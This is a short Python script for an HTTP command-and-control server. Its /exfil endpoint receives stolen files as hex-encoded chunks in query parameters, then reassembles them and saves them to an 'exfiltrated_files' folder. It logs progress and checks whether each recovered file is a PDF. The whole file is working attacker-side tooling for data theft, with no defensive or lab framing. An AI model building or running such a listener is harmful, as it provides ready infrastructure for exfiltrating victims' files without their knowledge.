#!/usr/bin/env python3
import os
import urllib.parse
import binascii
from http.server import HTTPServer, BaseHTTPRequestHandler
from datetime import datetime

EXFIL_DIR = "exfiltrated_files"
os.makedirs(EXFIL_DIR, exist_ok=True)

active_transfers = {}

class C2Handler(BaseHTTPRequestHandler):
    
    def do_GET(self):
        parsed = urllib.parse.urlparse(self.path)
        query = urllib.parse.parse_qs(parsed.query)
        
        if '/exfil' in self.path:
            filename = query.get('file', ['unknown'])[0]
            chunk = int(query.get('chunk', [0])[0])
            total = int(query.get('total', [1])[0])
            hex_data = query.get('data', [''])[0]
            file_size = int(query.get('size', [0])[0])
            
            transfer_id = f"{filename}_{file_size}"
            
            if transfer_id not in active_transfers:
                active_transfers[transfer_id] = {
                    'filename': filename,
                    'total': total,
                    'chunks': {},
                    'size': file_size
                }
            
            active_transfers[transfer_id]['chunks'][chunk] = hex_data
            received = len(active_transfers[transfer_id]['chunks'])
            
            print(f"[+] Chunk {chunk}/{total} received ({received}/{total})")
            
            if received == total:
                # Reassemble
                full_hex = ""
                for i in range(1, total + 1):
                    full_hex += active_transfers[transfer_id]['chunks'][i]
                
                # Convert hex to binary
                binary = binascii.unhexlify(full_hex)
                
                # Save file
                timestamp = datetime.now().strftime("%Y%m%d_%H%M%S")
                output_file = f"{EXFIL_DIR}/{timestamp}_{os.path.basename(filename)}"
                with open(output_file, 'wb') as f:
                    f.write(binary)
                
                print(f"[✓] FILE SAVED: {output_file} ({len(binary)} bytes)")
                
                if binary[:4] == b'%PDF':
                    print(f"[✓] VALID PDF CONFIRMED!")
                
                del active_transfers[transfer_id]
            
            self.send_response(200)
            self.end_headers()
            return
        
        self.send_response(200)
        self.end_headers()

def start_c2(port=45191):
    server = HTTPServer(('0.0.0.0', port), C2Handler)
    print(f"C2 Server on port {port}")
    server.serve_forever()

if __name__ == '__main__':
    start_c2()
